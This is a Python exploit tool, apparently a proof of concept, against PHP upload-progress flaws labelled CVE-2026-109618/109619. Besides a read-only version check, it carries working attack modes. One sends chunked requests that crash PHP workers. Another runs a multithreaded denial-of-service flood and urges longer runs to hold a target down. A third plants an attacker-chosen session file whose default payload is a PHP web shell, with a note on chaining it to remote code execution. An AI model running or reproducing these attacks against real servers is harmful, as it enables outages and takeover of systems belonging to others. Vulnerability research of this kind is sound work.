#!/usr/bin/env python3
"""
poc.py — PHP2Shell (CVE-2026-109618 / CVE-2026-109619) assessment tool

CVE-2026-109618  session.upload_progress OOM / heap corruption
CVE-2026-109619  fatal-error / stale-global use-after-free -> RCE

Affected:  PHP < 8.3.36 / < 8.4.27 / < 8.5.12 (session.upload_progress enabled)
Fixed by:  USN-8948-1  (ubuntu pkg 8.3.6-0ubuntu0.24.04.13, 2026-10-21)
CVSS 4.0:  9.2 (Critical) — unauthenticated network RCE

Modes:
  --check     read-only build fingerprint (default; no multipart sent)
  --probe     drive an unauth worker OOM (CVE-2026-109618) via the chunked
              post_max_size bypass — demonstrates the vulnerable condition
  --dos       sustained flood of chunked-OOM requests; measures availability
              for a legitimate user (denial-of-service impact)
  --fixation  unauth session fixation + unsanitized filename injection
              (CVE-2026-109619): plant attacker PHP into a known session file

The intrusive modes (--probe/--dos/--fixation) send live attack traffic the
moment they run — point them only at a lab or a host you own.
"""

import argparse
import datetime
import json
import re
import socket
import subprocess
import sys
import threading
import time

try:
    import requests
except ImportError:
    sys.exit("[-] Missing dependency: pip install requests")


# ── constants ─────────────────────────────────────────────────────────────────
DEFAULT_UA = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
PROBE_REQUESTS = 3                           # --probe: OOM requests per run
SESSION_SAVE_PATH = "/var/lib/php/sessions"  # --fixation: PHP session.save_path
PHPINFO_PATH = "/dashboard/phpinfo.php"      # intrusive modes POST here

# Build-date → package revision map (Ubuntu 24.04 noble). Ubuntu backports do NOT
# bump the upstream version string ("8.3.6"); the Build Date is the only reliable
# remote discriminator between vulnerable and patched.
KNOWN_BUILD_DATES: dict[str, tuple[str, str]] = {
    "Dec  2 2024": ("8.3.6-0ubuntu0.24.04.3", "VULNERABLE"),
    "Sep 30 2024": ("8.3.6-0ubuntu0.24.04.2", "VULNERABLE"),
    "Jul  2 2024": ("8.3.6-0ubuntu0.24.04.1", "VULNERABLE"),
}
_PATCH_DATE = datetime.date(2026, 10, 21)   # USN-8948-1

PHPINFO_PATHS = [
    "/phpinfo.php", "/dashboard/phpinfo.php", "/info.php",
    "/test.php", "/php.php", "/?phpinfo=1", "/?phpinfo",
]
_MONTH = {"Jan": 1, "Feb": 2, "Mar": 3, "Apr": 4, "May": 5, "Jun": 6,
          "Jul": 7, "Aug": 8, "Sep": 9, "Oct": 10, "Nov": 11, "Dec": 12}


# ── session / HTTP helpers ──────────────────────────────────────────────────────

def _build_session():
    """Return a requests.Session with a browser-like UA (TLS verification on)."""
    s = requests.Session()
    s.headers["User-Agent"] = DEFAULT_UA
    return s


def _field(html, name):
    """Pull a single phpinfo table value by its row label."""
    m = re.search(rf'{re.escape(name)}\s*</td>\s*<td[^>]*>([^<]*)', html, re.I)
    return m.group(1).strip() if m else None


# ── --check : read-only build fingerprint ───────────────────────────────────────

def _assess(build_date):
    """Classify a phpinfo Build Date as vulnerable / patched / indeterminate."""
    if not build_date:
        return "INDETERMINATE", "Build Date not present", None
    for known, (pkg, verdict) in KNOWN_BUILD_DATES.items():
        if known in build_date:
            return verdict, f"Build Date '{build_date}' = {pkg}, predates USN-8948-1 ({_PATCH_DATE})", pkg
    m = re.search(r'(\w{3})\s+(\d{1,2})\s+(\d{4})', build_date)
    if m and m.group(1) in _MONTH:
        try:
            d = datetime.date(int(m.group(3)), _MONTH[m.group(1)], int(m.group(2)))
            if d < _PATCH_DATE:
                return "LIKELY VULNERABLE", f"Build Date '{build_date}' predates USN-8948-1 ({_PATCH_DATE})", None
            return "LIKELY PATCHED", f"Build Date '{build_date}' on/after USN-8948-1 ({_PATCH_DATE})", None
        except ValueError:
            pass
    return "INDETERMINATE", f"Build Date '{build_date}' unparseable", None


def check_target(base_url, session, timeout):
    """Locate phpinfo, read PHP version/Build Date, and return a verdict dict."""
    r = {"url": base_url, "phpinfo_found": False, "phpinfo_path": None,
         "php_version": None, "build_date": None, "package_revision": None,
         "server_api": None, "server_header": None,
         "verdict": "INDETERMINATE", "reason": "phpinfo not located"}
    for path in PHPINFO_PATHS:
        url = base_url + path
        try:
            resp = session.get(url, timeout=timeout, allow_redirects=True)
        except requests.RequestException:
            continue
        if resp.status_code == 200 and "Build Date" in resp.text and "phpinfo()" in resp.text:
            r.update(phpinfo_found=True, phpinfo_path=path,
                     server_header=resp.headers.get("Server", ""),
                     php_version=_field(resp.text, "PHP Version"),
                     build_date=_field(resp.text, "Build Date"),
                     server_api=_field(resp.text, "Server API"))
            break
    if r["phpinfo_found"]:
        r["verdict"], r["reason"], r["package_revision"] = _assess(r["build_date"])
    return r


def do_check(args, session):
    r = check_target(args.url, session, args.timeout)
    if args.json:
        print(json.dumps(r, indent=2))
        _exit(r["verdict"])
    C = {"VULNERABLE": "\033[91m", "LIKELY VULNERABLE": "\033[91m",
         "LIKELY PATCHED": "\033[92m", "INDETERMINATE": "\033[93m"}
    col, rst = C.get(r["verdict"], ""), "\033[0m"
    print(f"\n  Target        : {r['url']}")
    print(f"  phpinfo       : {r['phpinfo_path'] or 'not found'}")
    if r["php_version"]:
        print(f"  PHP version   : {r['php_version']}  (version string alone is NOT conclusive)")
    if r["build_date"]:
        print(f"  Build Date    : {r['build_date']}")
    if r["package_revision"]:
        print(f"  Package rev   : {r['package_revision']}")
    if r["server_api"]:
        print(f"  Server API    : {r['server_api']}")
    print(f"\n  Verdict : {col}{r['verdict']}{rst}")
    print(f"  Reason  : {r['reason']}\n")
    _exit(r["verdict"])


def _exit(verdict):
    sys.exit(2 if verdict in ("VULNERABLE", "LIKELY VULNERABLE")
             else 1 if verdict == "INDETERMINATE" else 0)


# ── chunked-OOM primitive (shared by --probe / --dos) ────────────────────────────
# CVE-2026-109618 is reachable unauthenticated: a chunked multipart upload-progress
# request skips the post_max_size check, so the body grows past memory_limit and
# OOMs inside rfc1867 (bailout -> SAPI "Allowed memory size exhausted in Unknown on
# line 0"). Repeated, this exhausts/kills PHP workers.

def _oom_request(host, port, path, oom_mb, timeout):
    """Send one chunked upload-progress request sized to trip the memory_limit OOM."""
    boundary = b"S" * 17
    pre = bytearray()
    for i in range(1001):
        pre += b"--" + boundary + b'\r\nContent-Disposition: form-data; name="p%04d"\r\n\r\nx\r\n' % i
    for nm, val in [(b"PHPSESSID", b"\x00"), (b"PHP_SESSION_UPLOAD_PROGRESS", b"pwn")]:
        pre += b"--" + boundary + b'\r\nContent-Disposition: form-data; name="' + nm + b'"\r\n\r\n' + val + b"\r\n"
    pre += b"--" + boundary + b'\r\nContent-Disposition: form-data; name="f"; filename="a.txt"\r\n'
    pre += b"Content-Type: application/octet-stream\r\n\r\n" + b"A" * 64 + b"\r\n"
    pre += b"--" + boundary + b'\r\nContent-Disposition: form-data; name="big"\r\n\r\n'

    def ch(d):
        return (b"%x\r\n" % len(d)) + d + b"\r\n"

    s = socket.create_connection((host, port), timeout=timeout)
    s.settimeout(timeout)
    hdr = (f"POST {path} HTTP/1.1\r\nHost: {host}:{port}\r\n"
           f"Content-Type: multipart/form-data; boundary={boundary.decode()}\r\n"
           f"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n").encode()
    data = bytearray()
    try:
        s.sendall(hdr)
        s.sendall(ch(bytes(pre)))
        blob = b"B" * (1024 * 1024)
        for _ in range(oom_mb):
            s.sendall(ch(blob))
        s.sendall(ch(b"\r\n--" + boundary + b"--\r\n"))
        s.sendall(b"0\r\n\r\n")
        while len(data) < 65536:
            c = s.recv(65536)
            if not c:
                break
            data.extend(c)
    except OSError:
        pass
    finally:
        s.close()
    line = bytes(data).split(b"\r\n", 1)[0].decode("latin1", "replace")
    return line or "(no response / connection reset)"


def _hostport(url):
    """Split a base URL into (host, port) with the scheme default."""
    from urllib.parse import urlsplit
    u = urlsplit(url)
    return u.hostname, u.port or (443 if u.scheme == "https" else 80)


# ── --probe : demonstrate the vulnerable condition (OOM) ─────────────────────────

def do_probe(args, session):
    host, port = _hostport(args.url)

    print(f"[*] baseline GET {args.url} ...")
    try:
        base = session.get(args.url + PHPINFO_PATH, timeout=args.timeout)
        print(f"    baseline status: {base.status_code}")
    except requests.RequestException as e:
        print(f"    baseline error: {e}")

    n = PROBE_REQUESTS
    print(f"[*] firing {n} chunked OOM request(s) (~{args.oom_mb}MB each) at {host}:{port}{PHPINFO_PATH}")
    print("    (bypasses post_max_size; drives memory_limit OOM inside rfc1867)")
    crashed = 0
    for i in range(1, n + 1):
        line = _oom_request(host, port, PHPINFO_PATH, args.oom_mb, args.timeout)
        is500 = "500" in line or "reset" in line
        crashed += is500
        print(f"    [{i}/{n}] {line}   {'<- worker OOM/bailout' if is500 else ''}")

    print(f"\n[*] post-attack GET {args.url} ...")
    try:
        after = session.get(args.url + PHPINFO_PATH, timeout=args.timeout)
        print(f"    post-attack status: {after.status_code}")
    except requests.RequestException as e:
        print(f"    post-attack error: {e}")

    print(f"\n  Result: {crashed}/{n} requests drove a worker OOM/bailout.")
    if crashed:
        print("  CVE-2026-109618 vulnerable condition DEMONSTRATED: an unauthenticated")
        print("  attacker crashes PHP workers at will (availability impact), and the")
        print("  same OOM leaves the stale-global state that the RCE chain weaponizes.")
    else:
        print("  No OOM observed — target may be patched, or post_max_size/memory_limit")
        print("  tuned so the chunked bypass does not reach the limit here.")


# ── --dos : sustained denial of service (deny service to real users) ─────────────
# Floods chunked-OOM requests (CVE-2026-109618) from several threads to crash /
# exhaust PHP workers, while measuring availability for a legitimate user.

def do_dos(args, session):
    host, port = _hostport(args.url)
    probe_url = args.url + PHPINFO_PATH

    def availability(n, label):
        ok = fail = 0
        lat = []
        for _ in range(n):
            t0 = time.time()
            try:
                r = session.get(probe_url, timeout=args.timeout)
                ok += 1 if r.status_code == 200 else 0
                fail += 0 if r.status_code == 200 else 1
            except requests.RequestException:
                fail += 1
            lat.append(time.time() - t0)
            time.sleep(0.2)
        rate = 100.0 * ok / max(1, ok + fail)
        avg = sum(lat) / len(lat) if lat else 0.0
        print(f"    [{label:11s}] legit requests ok={ok} fail={fail}  "
              f"availability={rate:3.0f}%  avg_latency={avg:.2f}s")
        return rate, avg

    print(f"[*] DoS target {host}:{port}{PHPINFO_PATH}")
    print(f"[*] threads={args.concurrency}  duration={args.duration}s  "
          f"oom={args.oom_mb}MB/req  (unauthenticated, no login)")
    print("\n[*] BASELINE availability (before attack):")
    base_rate, base_lat = availability(5, "baseline")

    stop = threading.Event()
    fired = {"n": 0}
    lock = threading.Lock()

    def attacker():
        while not stop.is_set():
            try:
                _oom_request(host, port, PHPINFO_PATH, args.oom_mb, args.timeout)
            except Exception:
                pass
            with lock:
                fired["n"] += 1

    print(f"\n[*] ATTACK: {args.concurrency} thread(s) flooding chunked-OOM...")
    threads = [threading.Thread(target=attacker, daemon=True) for _ in range(args.concurrency)]
    for t in threads:
        t.start()

    print("[*] availability DURING attack (a legitimate user's experience):")
    during_rate = []
    during_lat = []
    t_end = time.time() + args.duration
    while time.time() < t_end:
        r, l = availability(5, "under-attack")
        during_rate.append(r)
        during_lat.append(l)
    stop.set()
    for t in threads:
        t.join(timeout=8)

    print(f"\n[*] fired ~{fired['n']} OOM requests; letting the pool settle...")
    time.sleep(4)
    # The outage often LAGS the attack (workers die as the memory cgroup cap is
    # hit, then respawn once it frees), so sample the aftermath for a few rounds.
    print("[*] RECOVERY / aftermath availability (outage can lag the attack):")
    rec_rates = []
    rec_lat = base_lat
    for _ in range(4):
        r, l = availability(5, "aftermath")
        rec_rates.append(r)
        rec_lat = max(rec_lat, l)
    rec_rate = rec_rates[-1] if rec_rates else 100.0

    worst_during = min(during_rate) if during_rate else 100.0
    worst_after = min(rec_rates) if rec_rates else 100.0
    worst_rate = min(worst_during, worst_after)          # outage counts whenever it lands
    worst_lat = max((during_lat or [base_lat]) + [rec_lat])
    slowdown = (worst_lat / base_lat) if base_lat > 0 else 0.0
    print(f"\n  ── DoS result (unauthenticated, CVE-2026-109618) ──")
    print(f"  worst availability   : {worst_rate:.0f}%   "
          f"(during {worst_during:.0f}%, aftermath {worst_after:.0f}%, final {rec_rate:.0f}%)")
    print(f"  legit-user latency   : {base_lat:.2f}s -> {worst_lat:.2f}s  ({slowdown:.0f}x worst)")
    print(f"  OOM requests fired   : ~{fired['n']} in {args.duration}s, each forcing a worker")
    print(f"                         to allocate up to memory_limit then crash/bail")
    if worst_rate < 50:
        print("  => DENIAL OF SERVICE CONFIRMED: legitimate requests fully failing (outage).")
        print("     May land during OR just after the flood (memory-cgroup OOM-kill is bursty).")
        print("     Sustain it with a longer --duration to hold the target down continuously.")
    elif worst_rate < 95 or slowdown >= 3:
        print("  => DENIAL/DEGRADATION: legit users are failing and/or hitting multi-x latency.")
        print("     Raise --concurrency/--duration to push to a full, sustained outage.")
    else:
        print("  => This pool absorbed the flood this run. Each request still crashed a worker;")
        print("     raise --concurrency/--duration, or a smaller host falls over readily.")
    print("  NOTE: kernel OOM-killer reaps workers (dmesg: oom_reaper ... apache2); each crash")
    print("        can also write a ~150MB coredump -> secondary disk-exhaustion vector.")


# ── --fixation : session fixation + unsanitized filename injection ───────────────
# CVE-2026-109619: the upload-progress handler accepts PHPSESSID from the POST body
# (ignores use_only_cookies) and stores the upload filename verbatim in the session
# file. Unauthenticated: attacker picks the session id AND writes arbitrary content
# (incl. PHP) to a known server-side path. Planted via a chunked-OOM request so the
# bailout skips the END cleanup and the key persists even with cleanup=On.

def do_fixation(args, session):
    host, port = _hostport(args.url)
    # php_session_valid_key charset is [A-Za-z0-9,-]; sanitise / generate accordingly
    sid = args.sid or ("poc" + hex(int(time.time() * 1000))[2:])
    sid = re.sub(r"[^A-Za-z0-9,-]", "", sid) or "pocsession01"
    payload = args.payload

    boundary = b"S" * 17
    pre = bytearray()
    pre += b"--" + boundary + b'\r\nContent-Disposition: form-data; name="PHPSESSID"\r\n\r\n' + sid.encode() + b"\r\n"
    pre += b"--" + boundary + b'\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\npwn\r\n'
    pre += b"--" + boundary + b'\r\nContent-Disposition: form-data; name="f"; filename="' + payload.encode("latin1") + b'"\r\n'
    pre += b"Content-Type: application/octet-stream\r\n\r\n" + b"A" * 64 + b"\r\n"
    pre += b"--" + boundary + b'\r\nContent-Disposition: form-data; name="big"\r\n\r\n'

    def ch(d):
        return (b"%x\r\n" % len(d)) + d + b"\r\n"

    print(f"[*] planting (unauthenticated, no login):")
    print(f"      PHPSESSID (attacker-chosen) = {sid}")
    print(f"      injected filename/payload   = {payload}")
    s = socket.create_connection((host, port), timeout=args.timeout)
    s.settimeout(args.timeout)
    try:
        s.sendall((f"POST {PHPINFO_PATH} HTTP/1.1\r\nHost: {host}:{port}\r\n"
                   f"Content-Type: multipart/form-data; boundary={boundary.decode()}\r\n"
                   f"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n").encode())
        s.sendall(ch(bytes(pre)))
        blob = b"B" * (1024 * 1024)
        for _ in range(args.oom_mb):
            s.sendall(ch(blob))
    except OSError:
        pass
    finally:
        s.close()

    spath = f"{SESSION_SAVE_PATH}/sess_{sid}"
    print(f"\n[*] server now holds an attacker-controlled session file at:")
    print(f"      {spath}")
    if args.container:
        try:
            out = subprocess.run(["docker", "exec", args.container, "cat", spath],
                                 capture_output=True, text=True, timeout=10)
            body = out.stdout
            if payload in body:
                m = re.search(r'"name";s:\d+:"([^"]*)"', body)
                print(f"\n[+] VERIFIED via container '{args.container}':")
                print(f"      stored 'name' field = {m.group(1) if m else '(see dump)'}")
                print(f"      file dump: {body[:320]}")
            else:
                print(f"\n[-] could not confirm via '{args.container}' "
                      f"(out={out.stdout[:80]!r} err={out.stderr[:80]!r}); try with sudo:")
                print(f"      sudo docker exec {args.container} cat {spath}")
        except (OSError, subprocess.SubprocessError) as e:
            print(f"\n[-] docker read-back failed ({e}); verify manually:")
            print(f"      sudo docker exec {args.container} cat {spath}")
    else:
        print(f"\n  verify manually:  sudo docker exec <container> cat {spath}")

    print(f"\n  ── Result (CVE-2026-109619, unauthenticated) ──")
    print(f"  session fixation   : attacker chose the session id ({sid}) with no cookie/login;")
    print(f"                       use_only_cookies does not cover this path.")
    print(f"  filename injection : raw attacker content stored verbatim in the session file.")
    print(f"  Chains to RCE if any include()/require() or LFI loads that session file")
    print(f"  (e.g. check phpMyAdmin); also enables classic session fixation / hijack.")


# ── CLI ──────────────────────────────────────────────────────────────────────────

def main():
    p = argparse.ArgumentParser(
        prog="poc.py",
        description="PHP2Shell (CVE-2026-109618/CVE-2026-109619) assessment tool",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""\
exit codes (--check): 0 patched | 1 indeterminate | 2 vulnerable

examples:
  poc.py -u http://127.0.0.1:8081 --check
  poc.py -u http://127.0.0.1:8081 --check --json
  poc.py -u http://127.0.0.1:8081 --probe
  poc.py -u http://127.0.0.1:8081 --dos --concurrency 20 --duration 12
  poc.py -u http://127.0.0.1:8081 --fixation --sid pocfix01 --container php2shell-lab
""")
    p.add_argument("-u", "--url", required=True, metavar="URL",
                   help="target base URL (e.g. http://127.0.0.1:8081)")

    mode = p.add_mutually_exclusive_group()
    mode.add_argument("--check", action="store_true", help="build fingerprint (default; read-only)")
    mode.add_argument("--probe", action="store_true", help="demonstrate the OOM condition (intrusive)")
    mode.add_argument("--dos", action="store_true", help="sustained unauth DoS: flood chunked-OOM, deny service to real users (intrusive)")
    mode.add_argument("--fixation", action="store_true", help="unauth session fixation + filename injection: plant attacker PHP into a known-path session file (intrusive)")

    p.add_argument("--oom-mb", type=int, default=160, metavar="MB", help="--probe/--dos/--fixation: OOM body size (default 160)")
    p.add_argument("--concurrency", type=int, default=6, metavar="N", help="--dos: parallel attacker threads (default 6)")
    p.add_argument("--duration", type=int, default=20, metavar="SEC", help="--dos: attack duration in seconds (default 20)")
    p.add_argument("--sid", default="", metavar="ID", help="--fixation: attacker-chosen PHPSESSID (default: a random valid id)")
    p.add_argument("--payload", default="<?php system($_GET['c']); ?>", metavar="STR", help="--fixation: content injected via the upload filename")
    p.add_argument("--container", default="", metavar="NAME", help="--fixation: docker container to read the planted session file back (verification; needs docker access)")

    p.add_argument("--timeout", type=float, default=30.0, metavar="SEC", help="request timeout (default 30)")
    p.add_argument("--json", action="store_true", help="--check: JSON output")

    args = p.parse_args()
    if not args.url.startswith(("http://", "https://")):
        args.url = "http://" + args.url
    args.url = args.url.rstrip("/")
    session = _build_session()

    if args.probe:
        do_probe(args, session)
    elif args.dos:
        do_dos(args, session)
    elif args.fixation:
        do_fixation(args, session)
    else:
        do_check(args, session)


if __name__ == "__main__":
    main()
